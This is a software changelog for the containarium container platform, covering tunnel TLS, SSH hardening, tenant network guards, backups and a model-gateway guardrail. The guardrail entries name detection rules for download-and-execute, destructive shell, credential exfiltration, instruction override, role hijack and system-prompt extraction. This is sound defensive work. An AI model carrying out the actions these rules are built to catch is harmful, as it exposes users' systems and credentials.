- **A token holding only `agents:run` (or `crews:run`) can now provision a skill's box** (#2504). The recipe path's inner create went through the public `CreateContainer` RPC, which checked the caller for `containers:write` a second time, so the first run of a skill on a daemon failed with `failed to provision container: … scope required: containers:write` — a hosted tracker dispatch always, `RunAgentSkill` and `RunCrew` whenever the box did not exist yet. The create now runs under the daemon's own authority once the entry point has authorised the caller for that box name (`DeployRecipe` still requires `containers:write`; a skill or crew run requires its own scope plus the tenant check on `agent-<skill>`), the public RPC is unchanged, and `deploy` refuses a context with no authenticated subject.
- **`containarium create` run on the daemon host applies the privileged-Podman policy** (#2495). The local create path set privileged Podman whenever Podman was enabled, without consulting `CONTAINARIUM_PRIVILEGED_PODMAN_POLICY`; it now asks the same policy check the daemon uses, as the system principal, so the setting is honoured there too.

## [0.103.0] - 2026-10-12

_Coding-agent boxes now come with the SDLC role skills, a box created without SSH keys is reachable again, and the
sentinel drops the cleartext tunnel path for good. Read "Upgrade notes" before rolling a sentinel._

### Upgrade notes
- **The temporary cleartext opt-out is gone.** v0.102.0's notes suggested starting a sentinel with
  `--tunnel-allow-cleartext=true` while some tunnel clients were not yet on TLS. From this release `true` makes the
  sentinel exit at startup with an error; `false` is accepted and does nothing. Upgrade every tunnel client (with
  `--sentinel-pin`) **before** upgrading the sentinel; see `docs/TUNNEL-REVERSE-PROXY.md`, "Upgrading to the TLS
  Transport". Hosts that run no sentinel are unaffected.
- **Coding-agent boxes get the SDLC skills only from a `release` that carries them.** The recipe and `code install`
  fetch the installer and the `sdlc-skills.tar.gz` asset from the release tag they are given; an older tag is skipped
  with a message, and any other fetch failure fails the install.

### Added
- **The hosted `issue-implementer` shares its engineering principles with the box-side `engineer-implement` skill** (#2488). Set `CONTAINARIUM_SDLC_SKILLS_BUNDLE` to the pinned `sdlc-skills.tar.gz` and the daemon verifies it against the digest compiled into the binary, then appends the `Engineering principles` section of `engineer-implement` under the skill's own contract (which keeps precedence: no GitHub access, never commit, `max_files` is a hard ceiling, the final message is exactly the JSON object). Opt-in and fail-safe: no path, a bundle that fails verification, or a missing section leaves the inline prompt untouched and logs why. `containarium agent get` shows `Prompt source: inline | sdlc-pin (<pin>)`, and `AgentSkill` carries `prompt_source` / `prompt_pin`. Not yet validated with a real model; run `scripts/engineer-crew-e2e.sh` on a configured daemon before enabling it.
- **Coding-agent boxes ship with the SDLC role skills** (#2065). The `coding-agent` recipe (new `sdlc_skills` parameter, default `true`) and `containarium code install` (for the Claude engine; `--no-sdlc-skills` skips) install the product, architect, engineer, QA, reviewer, DevOps, release and coordinator skills from [open-sdlc-skills](https://github.com/FootprintAI/open-sdlc-skills) into the box user's `~/.claude/skills`. The set is pinned by commit SHA and digest in `pkg/core/sdlcskills/sdlc-skills.lock` (that repo has no tags), packaged deterministically as the `sdlc-skills.tar.gz` release asset, verified by sha256 before anything is written, and rejected if the archive holds an unsafe path. Updates remove only what the installer previously wrote; `SDLC_SKILLS_OVERLAY_DIR` layers a team's own skills on top. A `release` older than this asset is skipped with a message; any other fetch failure fails the install.
- **The sentinel exports `containarium.sentinel.primary_preferred` to Cloud Monitoring** (#2485). The gauge (1 = on the best-priority backend, 0 = on a fallback) was only on `/metrics`, so `--metrics-export` could not back an alert for the stuck-on-a-fallback condition. It reuses the same computation as the `/metrics` series; the exporter's cost is now 8 fixed series per sentinel plus one per backend.

### Changed

- The sentinel no longer accepts the legacy cleartext tunnel handshake. The cleartext session path, its token-on-the-wire
  validation and the `AllowCleartext` field on `sentinel.TunnelServer` are removed; a tunnel client that still opens in
  the clear is answered with `tls required; upgrade the tunnel client and set --sentinel-pin` and counted in
  `sentinel_tunnel_cleartext_refused_total`. `--tunnel-allow-cleartext` is deprecated but still accepted so existing
  service units start: `false` does nothing and `true` makes the sentinel exit at startup with an error. The
  `sentinel_tunnel_sessions_cleartext` gauge and the status page's cleartext row are removed. **Upgrade tunnel clients
  (with `--sentinel-pin`) before the sentinel**; see `docs/TUNNEL-REVERSE-PROXY.md`, "Upgrading to the TLS Transport".

### Fixed
- **A box created with no SSH keys is reachable again** (#2489). `create_container` skipped the host-side jump-server account when no SSH key was supplied, so the box reached `RUNNING` but nothing could route SSH to it, and a later add-key failed with `host user ... does not exist`. Create now always makes the account (with no keys, failing and cleaning up like the keyed path does), and `AddSSHKey` creates a missing account for an existing, authorized box so boxes created before the fix can be repaired by registering a key.
- **`SubjectDigest` can no longer hang on a swapped path** (#2487). A path replaced by a FIFO between the directory walk and the open blocked the open forever; files are now opened `O_NONBLOCK`, the handle is re-checked, and non-regular entries are skipped, matching the existing guardrail stage.

## [0.102.0] - 2026-10-11

_A sentinel release. Four things change what a sentinel does on upgrade, so read "Upgrade notes" before rolling it:
tunnel sessions must be TLS, certificate sync is scoped per backend, the per-backend tunnel API ports bind to loopback,
and the sentinel now fails back to its preferred primary. Hosts that run no sentinel are unaffected._

### Upgrade notes

- **Tunnel clients must already be on TLS with a pin.** A tunnel client still opening with the legacy cleartext
  handshake is refused (`tls required; upgrade the tunnel client and set --sentinel-pin`). Start the sentinel with
  `--tunnel-allow-cleartext=true` temporarily if some are not upgraded yet.
- **A sentinel with an in-fleet backend (`--spot-vm`, `--backend-addr`, or `--provider none`) should declare that
  backend's domains** with `--backend-hostname`, `--backend-alias` and `--backend-base-domain` before upgrading, or none
  of that backend's certificates are served (a startup warning says so). A sentinel whose backends supply no
  certificates sees no difference.
- **Anything on another host that dials a sentinel's per-backend tunnel API port (`18000+N`)**, for example a daemon
  listing it in `--peers`, needs `--tunnel-api-bind-addr=<internal IP>` on the sentinel; the default is now `127.0.0.1`.
- **Failback is on by default.** The sentinel returns to its preferred primary on its own after it recovers;
  `--failback-checks=-1` restores the old behaviour.

### Changed

- The sentinel now requires TLS for tunnel sessions by default: `--tunnel-allow-cleartext` defaults to `false`, and
  `sentinel.NewTunnelServer` leaves `AllowCleartext` unset. A tunnel client that still opens with the legacy cleartext
  handshake is answered with `tls required; upgrade the tunnel client and set --sentinel-pin` and counted in
  `sentinel_tunnel_cleartext_refused_total`. Tunnel clients already connecting over TLS with `--sentinel-pin` are
  unaffected. If some tunnel clients have not been upgraded yet, start the sentinel with
  `--tunnel-allow-cleartext=true` until `sentinel_tunnel_sessions_cleartext` stays at zero, then remove the flag (see
  `docs/TUNNEL-REVERSE-PROXY.md`, "Upgrading to the TLS Transport").

- Per-backend tunnel API listeners bind to loopback by default (#2467). The listener the tunnel server opens for each
  tunnel backend (`18000+N`, forwarding to the backend's port 8080) used to bind to every interface; it now binds to
  `127.0.0.1`. New sentinel flag `--tunnel-api-bind-addr` (default `127.0.0.1`, a bare IP) for deployments where a
  daemon on another host lists that port in `--peers`. Nothing in the repository dials these ports from another host:
  the sentinel reaches each backend through its loopback alias for health checks, key and cert sync and the `/peer/`
  proxy, and daemons discover tunnel backends through `--sentinel-url`. The `containarium daemon --peers` help now
  shows a peer daemon's own address.
- Certificate sync is scoped per backend (#2468). The sentinel used to keep one certificate map that every backend's
  `/certs` sync replaced. Each backend now has its own set and the served map is a merge: a sync replaces only that
  backend's set and keeps only certificates for the domains it is registered for (a tunnel backend's primary
  declaration; for the in-fleet backend, the new `--backend-hostname`, `--backend-alias` (repeatable) and
  `--backend-base-domain` (repeatable) flags, which must be lowercase DNS names with at least two labels and no
  wildcards or the sentinel refuses to start). A hostname or alias covers exactly that name; a base domain covers
  itself, `*.<base>` and every name under it. Out-of-scope entries are dropped and counted in
  `sentinel_cert_sync_rejected_total{backend="<id>"}`. An empty `/certs` response never replaces the store; a response
  that does not decode, or whose entries are all out of scope, is a sync error that keeps the previous set. When two
  backends share the best match for a domain, neither's certificate is served for it until one stops supplying it. A
  backend with no registered domains supplies no certificates, and a sentinel with an in-fleet backend and none of the
  flags set logs a warning at startup (`docs/SENTINEL-DESIGN.md` has the precedence rules).

### Fixed

- The sentinel now fails back to its preferred primary after it recovers (#2476). It already failed over when the
  primary's health check failed, but nothing ever moved traffic back: the active primary stayed on the fallback until
  the sentinel was restarted. Where the fallback is a tunnel backend that cannot serve the primary's hostnames, a
  short health blip on the primary became a long outage (the CDN returned 525 for about 35 minutes in one case). A
  backend with a better (lower) priority than the active primary is now restored once it has been healthy for
  `--failback-checks` consecutive checks (default 4; never below `--healthy-threshold`; negative disables), logged as
  `failback: <from> → <to>`. Backends of equal priority never displace each other, so a flapping primary does not
  oscillate. `/metrics` gains `sentinel_failback_total` and `sentinel_primary_preferred` (0 while the sentinel is on a
  fallback). `docs/TUNNEL-REVERSE-PROXY.md` already described this behaviour; the code now does it.

## [0.101.4] - 2026-10-11

_Patch release for the tunnel **client** (`containarium-tunnel`, `hypervisor-agent`): it takes effect on each tunnel host
only once that host's binary is upgraded and its tunnel client restarted. Hosts that run no tunnel client change nothing._

### Fixed

- The tunnel client's reconnect backoff now starts over after a session that stayed up (#2473). It used to double on
  every disconnect up to 60 s and never reset, so a client that had reconnected a handful of times over its life waited
  a full minute after every later sentinel restart (a long-lived client reconnected after about 60 s where a fresh one
  took 4 s). The delay now escalates only across consecutive failed or short-lived sessions (a session of 30 s or more
  resets it), carries up to ±20 % jitter so clients do not retry in lockstep, and the log shows the delay actually
  waited.

## [0.101.3] - 2026-10-11

_Patch release for the sentinel. Only the `containarium sentinel` process is affected; hosts that do not run a sentinel
change nothing observable. Upgrade the sentinel first. Until it is upgraded, restarting the primary backend's daemon can
take the sentinel down (see the first entry)._

### Fixed

- The sentinel no longer loops its own HTTPS traffic back into itself after a failover to a tunnel backend (#2470).
  In hybrid (ConnMux) mode the passthrough fallback for traffic matching no registered primary was a TCP dial to the
  elected backend's loopback alias (`127.0.0.N:443`). Nothing listens on that address except the mux itself (it
  listens on the wildcard `:443`), so the dial connected back to the sentinel, was routed again, fell back again, and a
  single client connection became an unbounded chain of about 100 KB per hop: more than 8,000 connections in under a
  second, enough to hit a 384M memory cap in a fraction of a second. It surfaced as the sentinel being OOM-killed (and
  the public edge returning 520s) whenever the primary backend's daemon restarted. A tunnel backend's fallback now goes
  through its tunnel, as a tunnel-promoted primary already did, and a TCP fallback or primary that resolves to loopback
  on the sentinel's own HTTPS port is refused and logged (rate-limited).

## [0.101.2] - 2026-10-10

_Completes the sentinel tunnel TLS transport that v0.101.0 and v0.101.1 shipped half of. Those releases changed the
tunnel **client** to require a sentinel pin and never fall back to cleartext, but the sentinel could not yet present a
tunnel identity, so a tunnel host upgraded to either release could not reconnect. Do not run `containarium tunnel` or
`hypervisor-agent` from v0.101.0 or v0.101.1; upgrade to v0.101.2 (see "Upgrading tunnel hosts" below)._

### Added

- The sentinel now presents a tunnel identity and prints its pin (#2457). When a tunnel server runs (`--provider=tunnel`
  or hybrid mode) the sentinel loads its tunnel identity from `--tunnel-tls-identity` (default
  `/etc/containarium/sentinel-tunnel-identity.pem`), or generates and saves it with mode `0600` on first start, and
  installs it on the tunnel server. A restart reuses the same identity and pin. `containarium sentinel tunnel-identity`
  prints the pin as `sha256:<64 hex>`, the form `--sentinel-pin` takes; it only reads the file and fails if it does not
  exist yet. `--tunnel-allow-cleartext` (default `true`) keeps accepting the legacy cleartext handshake from older
  clients, logging a deprecation line per session, so a fleet can be moved over one host at a time; set it to `false`
  once every tunnel client sends a pin. `docs/TUNNEL-REVERSE-PROXY.md` is rewritten for the TLS transport, ALPN routing
  and the session-bound token proof.
- `containarium pool join` takes `--sentinel-pin` (#2458): repeatable, comma-separated values and the tunnel client's
  `CONTAINARIUM_TUNNEL_SENTINEL_PIN` env fallback are accepted. The pins are validated and rendered into the tunnel
  unit it writes, and `pool join` now fails with a clear error when none is supplied, matching the tunnel client.

- `containarium code run` now says, once at start, whether the run's model responses are scanned by the inbound
  guardrail (#2367): `SCANNED` (gateway credential and an inbound BLOCK rule in force), `NOT SCANNED` with the reason
  (gateway credential but no inbound rule, or the box's own provider key, which never crosses the gateway), or
  unknown when the server policy cannot be read. New `CodeModelTrafficScanning` enum in `guardrail.proto`. The
  `code_run` MCP tool prints the same line.
- The daemon's model gateway now enforces the server guardrail policy on model responses (#2367). It reads the
  policy from the `GuardrailPolicyService` store, scans with the in-process reference engine whenever the policy
  carries an inbound BLOCK rule, and audits each block as `model_gateway.inbound_block` (no response text). A policy
  Set invalidates the gateway's cached read, and queued audit entries flush on shutdown. With no inbound BLOCK rule
  nothing changes. Note that a daemon whose policy store is unreachable at start now refuses model calls until it
  recovers (fail closed, as designed).

### Fixed

- The model gateway no longer reads the inbound policy on every call (#2454). A successful read is reused for
  `InboundPolicyTTL` (default 5 s) and concurrent callers share one refresh; a read error is not cached and still
  keeps the last known policy. `Gateway.InvalidateInboundPolicy` forces a re-read when the policy changes.
  `/__gateway/status` gains `hold_seconds`, `hold_bytes` histograms and `policy_reads`, and the design doc lists the
  timeout ceilings a held response runs under.

### Upgrading tunnel hosts

Units that already exist are not rewritten by `pool join`. For each host that runs `containarium-tunnel.service` (and
any `hypervisor-agent`): read the pin on the sentinel with `containarium sentinel tunnel-identity`, add it to the unit
as `CONTAINARIUM_TUNNEL_SENTINEL_PIN` (a systemd drop-in is enough; a v0.100.x client ignores it), then upgrade the
binary and restart the tunnel. A v0.100.x tunnel client keeps working against a v0.101.2 sentinel while
`--tunnel-allow-cleartext` is `true`.

## [0.101.1] - 2026-10-10

_Patch release: the v0.101.0 sidecar images failed the release Trivy gate, so v0.101.0 was not a complete release.
Use v0.101.1._

### Fixed

- Sidecar images carry fixes for the v0.101.0 release Trivy findings. The v0.101.0 `containarium-sshpiper` and
  `containarium-otel-sidecar` images shipped Go 1.26.8 and `golang.org/x/net` 0.58.0/0.59.0, which carry
  CVE-2026-78667, CVE-2026-78669 and CVE-2026-97031 (denial of service in `net/http`, HTTP/2 and `crypto/tls`).
  The sshpiper image now builds on Go 1.26.9 with `x/net` v0.60.0 pinned. The OTel sidecar no longer downloads the
  upstream `otelcol-contrib` v0.162.0 release binary, which embeds the vulnerable versions and has no fixed release;
  it compiles a collector from `sidecars/otel-sidecar/builder-manifest.yaml` with the collector builder, containing
  only the components `config.yaml` uses (OTLP receiver, resource and batch processors, OTLP/HTTP exporter, health
  check) on Go 1.26.9 with `x/net` v0.60.0. Same binary path, config and entrypoint.

- The model gateway's inbound scan no longer rewrites upstream errors as guardrail blocks (#2453). A non-2xx
  response with an unrecognised content type (a 429 with a text body, a load-balancer page) is passed through with
  its real status and `Retry-After`, so client backoff works, and is counted as `upstream_errors` in
  `/__gateway/status` instead of `coverage_gap`. A 2xx with an unrecognised content type is still blocked.

## [0.101.0] - 2026-10-10

### Added

- Egress allow-list preset and plan (#2440). `containarium network-policy set <tenant> --egress-preset
  allow-list-only` makes the allow-list the tenant's whole egress policy and allows the box's DNS resolver
  (the bridge gateway) implicitly, so a forgotten resolver cannot blackhole name resolution. The mode is
  unchanged, so a tenant can soak in log-only first. New `NetworkPolicy.egress_preset` field and
  `EgressPreset` enum, stored in a new `egress_preset` column. New `PlanNetworkPolicy` RPC
  (`GET /v1/network-policies/{tenant}/plan`) and `containarium network-policy plan <tenant> --since 24h`
  aggregate the tenant's deny audit rows by destination, subtract what the current egress CIDRs already
  allow, and print ready-to-paste `--egress-cidr` flags. `audit.QueryParams` gains an exact-match
  `ResourceID` filter. Runbook: "Allow-list-only preset and plan".

- Rogue SSH listener detection (#2439). The box sshd posture pass now also probes each running box,
  with one exec per box per pass, for listening sockets held by an SSH server (`sshd`, `dropbear`,
  `tinysshd`) that is not the distro sshd on a port its `sshd_config` declares, and records a HIGH
  `THREAT_RULE_ID_BOX_ROGUE_SSH_LISTENER` finding with new typed `ListenerEvidence` (port, bind
  address, pid, binary, reason). Record-only: it never touches the tenant's process. It also catches
  the stock sshd started with `-f`/`-o`, and works on boxes with no OpenSSH installed. Turn it off
  with `CONTAINARIUM_SSH_LISTENER_CHECK_DISABLE`.

- Per-container OpenVAS scan opt-in is now persisted (#2426). New `pentest_scan_opt_ins` table, `SetPentestScanOptIn`
  and `ListPentestScanOptIns` RPCs (`PUT /v1/pentest/scan-opt-ins/{container_name}`, `GET /v1/pentest/scan-opt-ins`),
  and `containarium security scan-opt-in allow|refuse|list`. The container's owner or an admin records the decision with
  a reason; the latest decision is kept with who and when, and each change is written to the audit log as
  `pentest.scan_opt_in.set`. A recorded decision wins over `CONTAINARIUM_OPENVAS_OPT_IN` in both directions (an
  owner's refusal beats `*`), and an unreadable decision skips the container rather than assuming consent.

- Guardrail deploy gate (#2368, slice C). A recipe can declare `guardrail_gate` (`dataset_path`, `require_kinds`).
  `DeployRecipe` then requires `guardrail_input` (`staging_ref` and the attestation). Before any container exists it
  refuses async, a missing server policy or trusted signer, a policy read error and a missing input. It snapshots the
  staged dataset from `<--guardrail-staging-root>/<name>/<staging_ref>` and verifies the snapshot against the server
  policy and its trusted signers. Every refusal is `FAILED_PRECONDITION` (a policy read error is `UNAVAILABLE`, a full
  disk while copying the snapshot is `RESOURCE_EXHAUSTED`), no daemon-side path is echoed, and no box is created. On PASS it copies exactly the verified snapshot to `dataset_path`, then runs `post_start`.
  `containarium recipe deploy` gains `--guardrail-staging-ref` and `--guardrail-attestation`; the daemon gains
  `--guardrail-staging-root` and `--guardrail-snapshot-dir` (daemon-private, outside the staging root; default the OS
  temp dir). A present but empty `guardrail_gate:` in a recipe, or an unknown key under it, is refused at load. Nothing on the platform
  stages a dataset yet (the `ship` verb is a documented gap), and no built-in recipe is gated.

- OpenVAS (Greenbone) pentest module (#2426, scanner side). `internal/pentest` gains an `openvas` module that drives
  a dedicated scanner box through `gvm-cli` and imports results into the existing findings store, with CVSS mapped
  to the pentest severity scale. Scanning is opt-in per container (`CONTAINARIUM_OPENVAS_OPT_IN`; empty scans
  nothing), uses the "Full and fast" config that excludes dangerous NVTs, runs at most two tasks at once, and stops
  a scan after two hours. Findings never feed auto-quarantine. Owner notification and the default-on policy are
  tracked separately; the opt-in list is not yet persisted per box, and feed age and last-run status are not yet in
  the API. See `docs/OPENVAS-SCANNING.md`.

- Guardrail inbound foundations (#2367, slice A; the model-gateway enforcement is a later slice, so nothing is
  deployed behaviour yet). `GuardrailKind` gains `UNSAFE_CODE` and `PROMPT_INJECTION`, and the in-tree reference
  engine ships text-shape rules for them: `DOWNLOAD_EXECUTE`, `DESTRUCTIVE_SHELL` and `CREDENTIAL_EXFIL` for unsafe
  code, `INSTRUCTION_OVERRIDE`, `ROLE_HIJACK` and `SYSTEM_PROMPT_EXFIL` for prompt injection. They match shapes, not
  intent. `internal/guardrail` also gains a typed `InboundDecision` and `InboundReason` (clean, finding, coverage
  gap, engine error, over limit, policy unavailable) with `DecideInbound`, so a caller gets a reason it can audit
  rather than a bare allow or block. The `Scan` RPC is unchanged and the outbound CLI still asks only for PII and
  SECRET. The reference engine's rules version changes, so new attestations name a new `rules@...` version.
- **Managed backup key mode** (#2402). `backup create --key-mode managed|both|age-recipient`: in `managed` mode the
  daemon generates a fresh age identity per backup, wraps it through the configured KMS client
  (`CONTAINARIUM_BACKUP_KMS_KEY_NAME`; GCP, AWS, Vault or the in-process test backend), and records `wrapped_key`,
  `kek_id` (the exact KMS key version that wrapped it) and `key_mode` on the backup record. `both` also encrypts to
  the `--age-recipient`. The `.meta.json` sidecar is uploaded next to the dump on GCS and removed with it on prune, and
  the plaintext identity never touches the host disk. Design: managed backup encryption (cloud-side design doc).
- **Hook dumps with a declared format** (#2405). `backup create --hook-format pg_custom` (new `BackupRecord.hook_format`)
  declares that a `--hook`'s output is a `pg_dump -Fc` archive, so `backup verify` runs the full check set on it
  (restore into the throwaway target, relation count from `pg_restore --list`) instead of refusing the stream as opaque.
  Undeclared hook output stays `OPAQUE` and is refused as before.
- **Restore and verify with the managed key** (#2403). `backup restore --managed --latest --user <tenant> --database <db>
  --target <tenant>-container` and `backup verify --managed`: the CLI and the `restore_backup` / `verify_backup` MCP
  tools unwrap the record's wrapped key with the operator's own KMS credentials (`CONTAINARIUM_KMS_BACKEND=gcp` plus
  `CONTAINARIUM_GCP_KMS_TOKEN` or `_TOKEN_FILE`; every unwrap is a KMS `Decrypt` audited under that principal), pick
  the newest record for a tenant and database, and restore into a named target container (`RestoreBackupRequest.target_container`);
  the server derives the target's tenant from the container name and authorizes it. New package `internal/backupkey`.
  The client binary still links no Postgres driver.
- **Coding-tool egress policy** (#2378): `CodingToolEgressPolicyService` (admin-only `GET`/`PUT`, a required `mode`),
  `containarium code egress-policy get|set|delete` and the `code_egress_policy` MCP tool. The policy logic is the pure
  package `internal/codeegress`.
- **Server-side guardrail policy** (#2368, B1): `GuardrailPolicyService` (`GET`/`PUT /v1/guardrail/policy`; `Get` is
  open to any authenticated caller, `Set` is admin-only; Postgres-backed, fails closed when the store is unavailable,
  in-memory without a database), `containarium guardrail policy get|set`, and the read-only `guardrail_policy_get` MCP
  tool. Design: `docs/architecture/guardrail-inbound-and-server-policy.md`.
- **Guardrail staging area** (#2368, C2): `internal/guardrailstage` snapshots a `staging_ref` under the daemon's
  staging root into a private `0700` directory before the gate verifies it, refusing any ref that could leave the root
  (absolute, `..`, non-clean, or through a symlink) and skipping symlinks inside the dataset, so the bytes verified are
  the bytes delivered.
- **TTL-aware dual-stack domain resolver with rotation overlap** (#2379): network-policy domain rules refresh on the
  record's TTL (capped at 60s), carry A and AAAA addresses, and keep the previous set for two refresh intervals after a
  rotation; a failed lookup keeps the last good set. `internal/hostcheck` gains the egress prerequisite checks
  (kernel >= 6.6, cgroup v2, `cgroup_skb` attach).

### Changed

- **Breaking:** a set-but-empty or whitespace-only `CONTAINARIUM_PRIVILEGED_PODMAN_POLICY` now refuses daemon
  startup with an error naming the variable, instead of granting privileged Podman to every caller (#2345).
  Env files or unit templates that use `CONTAINARIUM_PRIVILEGED_PODMAN_POLICY=` to mean unset must omit the
  assignment or specify `all`, `admin-only` or `disabled`. A truly unset variable still defaults to `all` with
  a warning; case and whitespace variants of valid values keep working.

- `containarium guardrail apply` and `guardrail verify` now read the server-side guardrail policy when a server is
  named explicitly with `--server` or `CONTAINARIUM_SERVER` (#2368, slice C). A login's default server does not count:
  logging in does not make these commands contact the platform. This reverses the old "every guardrail verb is
  local" property for that one read, which carries the caller's credentials and no dataset content. `apply` runs
  under the server's policy, refuses a `--policy` file that does not hash to it, and warns when `--sign-key` is
  missing or not a trusted signer. `verify` requires the attestation's policy hash to equal the server's and its
  signer to be one of the server's trusted signers. If the named server cannot be reached or answers with an error
  (TLS, timeout, 5xx, unauthenticated, store error), both fail with a non-zero exit and never fall back to local
  mode. With no named server, or a named server that has no policy, both keep the old local behaviour (`verify` then
  needs `--public-key`) and say the result is NOT server-attested or NOT server-trusted.
- `GuardrailEngineService.Scan` now refuses a request that names a kind the engine has no rules for, with
  `FAILED_PRECONDITION`. Before, the engine skipped that kind without saying so and returned a clean result for a
  kind it never looked at.
- Release tooling: a tag with a pre-release suffix (`v0.101.0-rc.1`) is published as a GitHub pre-release, pushes
  only its exact image tag (the `latest`, `latest-stable` and minor-series tags keep pointing at the newest full
  release), and does not publish to PyPI. `releases/latest`, and so the daemon's update check and the host install
  path, keep serving the newest full release; an rc is installed on the dev rung by exact tag only.
- Toolchain: Go 1.26.9 and `golang.org/x/net` v0.60.0 (#2412), clearing the govulncheck advisories GO-2026-6604 to
  GO-2026-6617 that had turned the lane red for every PR.

### Fixed

- Responses the model gateway's inbound scan blocks are now metered (#2452). The provider bills for the tokens
  of a blocked response, but the block returned before the usage parse, so quota and spend never saw them. The
  usage in the held bytes (JSON, or the final usage event of a stream) is recorded with the meter, the per-tenant
  policy window and the usage sink, and `blocked_calls` on `/__gateway/usage` rows counts the blocked share. A
  response that hit the hold limit is truncated, so nothing is recorded for it rather than a made-up number.

- The model gateway's inbound-block audit write no longer runs on the request path (#2451). It was synchronous
  under a 15 s timeout, so with the audit store down (also the likeliest reason for policy-unavailable refusals)
  every refused request could wait that long before getting its 503. Entries now go through a bounded queue to one
  worker with a 3 s write timeout; a full queue drops the newest entry and counts it. `/__gateway/status` gains
  `audit_queued`, `audit_dropped` and `audit_failed`, `Config` gains `InboundAuditQueue` and
  `InboundAuditTimeout`, and `Gateway.FlushInboundAudit` drains the queue for shutdown.

- agent-box no longer drops a request its MCP client sent right before closing stdin. The stdio
  server library cancels in-flight work on EOF before it drains its tool-call queue, so a
  `process_start` from a one-shot pipe, or from an SSH session that dropped straight after the
  call, could be lost under load. agent-box now withholds EOF from the server
  until every request it has read is answered (bounded by a 30 s grace period). This is what made
  `TestSpawn_SurvivesParentExit/framed` flaky in CI; that test now also asserts the
  `process_start` response itself, so a dropped call is reported as such. The sentinel tunnel
  tests poll for their listeners instead of sleeping 100 ms, which produced "connection refused"
  on loaded runners.

- Boxes are now key-only for SSH (#2424). A box's sshd previously inherited the image default
  (`PasswordAuthentication yes`), and the owner's `NOPASSWD` sudo was one `passwd` away from making
  that reachable from the tenant's other boxes, the LAN on direct in-network backends, or anywhere a
  reverse tunnel pointed. Provisioning now writes `/etc/ssh/sshd_config.d/00-containarium.conf`
  (`PasswordAuthentication no`, `KbdInteractiveAuthentication no`, `PermitEmptyPasswords no`) before
  (re)starting sshd, into baked base images too. A new daemon-side posture reconciler re-reads every
  running box's effective sshd configuration through the incus file API every 10 minutes
  (`CONTAINARIUM_SSHD_POSTURE_INTERVAL_MINUTES`, `CONTAINARIUM_SSHD_POSTURE_DISABLE`), re-asserts the
  drop-in when it is missing or altered, and records tampering as a `THREAT_RULE_ID_BOX_SSHD_PASSWORD_AUTH`
  security finding (MEDIUM when the pass closed it, HIGH when the box is still permissive) with
  `ConfigEvidence` naming the directive and file. Existing boxes are backfilled silently on the first
  pass. The public SSH ingress was already key-only (the sentinel pipes to the backend host sshd, not
  the box); this closes the in-network and reverse-tunnel paths for the stock sshd.

- `scripts/tenant-guard-legit-flows-e2e.sh` no longer reports a reachable box as a timeout on its `host -> box` row. The
  probe piped the connect into `grep -q refused` under `set -o pipefail`, so the failing connect's status became the
  pipeline's even when `grep` matched, and a box with nothing listening on the port (an RST, so reachable at L3) was
  reported as a timeout. It failed on any fixture without an sshd. The output is now captured first and the captured
  text is matched, as `core-guard-legit-flows-e2e.sh` does since #2323. No guard behaviour changed.

### Removed

- The dead `SecurityConfig.require_ssh_keys` and `SecurityConfig.min_password_length` proto fields
  (#2424). Nothing read them: `config.proto` declares no service, so `SecurityConfig` was never
  reachable over the API, the CLI or the MCP server, and the key-only guarantee they implied is now
  enforced by the provisioner's sshd drop-in and the posture reconciler instead. Tags 5 and 6 and
  both names are reserved.

- Inbound guardrail enforcement at the model gateway (#2367, slice B2). When the server guardrail policy carries a
  BLOCK rule for an inbound kind (`UNSAFE_CODE`, `PROMPT_INJECTION`), the gateway holds each proxied model response
  (JSON or event stream) inside the proxy until it is complete, scans its text parts and tool-call arguments through
  the guardrail engine, and either replays the held bytes unchanged or answers a typed 502 error body
  (`guardrail_inbound_block`) with no model output. Every failure to scan blocks: engine error or timeout, an
  unsupported kind, a coverage gap, a compressed or unrecognised body, and a held message over the configurable byte
  limit (default 8 MiB). A policy read error keeps the last known policy; on cold start with a provider wired the
  gateway is not ready (`/__gateway/healthz` 503) and refuses model calls with a typed 503 until the first read. Each
  block writes an audit entry through a new `InboundAuditSink` (kinds and counts, never the flagged text) and
  increments a per-reason and per-kind counter on `/__gateway/status`. With no inbound BLOCK rule, no policy, or no
  policy provider (the standalone binary, which says so at startup) the gateway behaves exactly as before. Holding a
  stream costs time to first token for scanned tenants only.

## [0.100.0] - 2026-10-08

### Changed

- **Breaking:** the per-container ACL (`UpdateContainerACL`) no longer carries ingress rules: a custom request with
  ingress rules is refused with `INVALID_ARGUMENT` that names the replacement, and the named presets keep only
  their egress half. Incus evaluates every attached ACL, so a per-container ingress allow could re-open what the
  tenant guard closed (#2359). Egress rules are unchanged.

- **Breaking: tenant containers on a shared backend can no longer reach each other, and both Incus NIC-ACL guards
  are on by default** (#2347, design `docs/architecture/tenant-network-guard.md`). A new tenant network guard
  attaches one Incus network ACL per tenant to every tenant container's NIC: ingress default-drop, allowing only
  the host gateway, the core initiators (Caddy and a co-located control plane) and the tenant's own containers.
  Egress is untouched (it stays the eBPF enforcer's). A box is guarded at birth, before its first start; a box that
  cannot be guarded is removed and the create fails with `FAILED_PRECONDITION`. Pre-existing boxes are guarded on
  the daemon's first pass; one that cannot be is left running and reported. The core-infra guard (#2084) changes
  its default the same way. `CONTAINARIUM_TENANT_GUARD` and `CONTAINARIUM_CORE_GUARD` now treat unset as
  `enforce`; only `off` disables, and anything else fails closed to `enforce`. Both guards need Incus's `nftables`
  firewall driver and the `network_bridge_acl_devices` API extension (Incus 6.9+; the Zabbly 7.x builds have it, Ubuntu's
  packaged Incus 6.0.0 does not). A host that cannot carry bridge NIC ACLs at all is **not** guarded: creates
  still succeed, the daemon logs the gap once, and the guard's status reports it, so a missing capability never
  turns into an outage. What changes for tenants: reaching a *co-tenant's*
  box by bridge address is denied; reaching your own other boxes, Caddy, OTel, DNS, DHCP and the internet is not.
  An operator who needs the old behaviour on a host sets `CONTAINARIUM_TENANT_GUARD=off`.

### Added

- `containarium guardrail scan|apply|verify|keygen`: run a detection engine over a directory, redact findings into stable placeholder tokens, re-scan the result as a token-aware gate, and sign an ed25519 `GuardrailAttestation` a consumer verifies before using the data. New proto contract `GuardrailEngineService` (engines plug in behind it; the in-tree reference engine is regex-only and says so) and `internal/guardrail`. Design: `docs/architecture/guardrail.md`.

- `NetworkPolicy.allow_from_tenants` and `containarium network-policy set <tenant> --allow-from-tenant <other>`
  (#2359): the one way to let another tenant's containers reach yours over the bridge. The tenant network guard
  turns every box of a listed tenant into an allowed ingress source on the listing tenant's NIC ACLs;
  one-directional, normalised on set, and the tenant itself is refused (same-tenant traffic is
  `allow_intra_tenant`). Stored in a new `allow_from_tenants` column (added in place on upgrade).
